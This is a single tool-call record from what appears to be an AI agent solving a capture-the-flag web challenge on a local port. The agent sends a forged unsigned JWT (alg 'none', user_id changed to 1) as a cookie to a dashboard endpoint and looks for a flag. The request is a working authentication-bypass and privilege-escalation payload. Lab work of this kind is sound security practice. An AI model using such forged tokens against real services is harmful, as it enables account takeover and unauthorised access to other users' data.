# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用alg:none且保留username=test/user_type=custome仅改user_id=1，排除400因字段不一致触发

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to batch if single fails","directly_call_identifier":"jwt_alg_none_user_id_1_test_only","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxLCJ1c2VyX3R5cGUiOiJjdXN0b21lciJ9.; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahgMQg.md8AzbzUB5ieIL_Stqj2zi9WV_c","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32793/dashboard"},"human_readable_thought":"使用alg:none且保留username=test/user_type=custome仅改user_id=1，排除400因字段不一致触发","next_movements":[{"id":"forge_jwt_with_modified_user_id","op":"done"},{"id":"jwt_idor_test","op":"done"}]}
```

